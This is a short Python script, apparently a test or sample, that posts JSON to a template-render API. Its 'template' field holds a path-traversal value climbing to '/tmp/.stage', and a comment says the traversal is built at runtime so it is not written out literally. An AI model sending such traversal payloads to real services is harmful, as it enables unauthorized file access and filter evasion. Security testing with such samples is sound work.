# JSON POST with a Base64 field whose template path climbs into a temp
# directory. The climb is built at runtime rather than written out.
import base64
import json
import urllib.request

payload = {
    'template': '../' * 8 + '/tmp/.stage',
    'data_b64': base64.b64encode(b'hello').decode('ascii'),
}
req = urllib.request.Request('http://198.51.100.7:8081/api/v1/render',
                             data=json.dumps(payload).encode('utf-8'), method='POST')
urllib.request.urlopen(req, timeout=10).read()
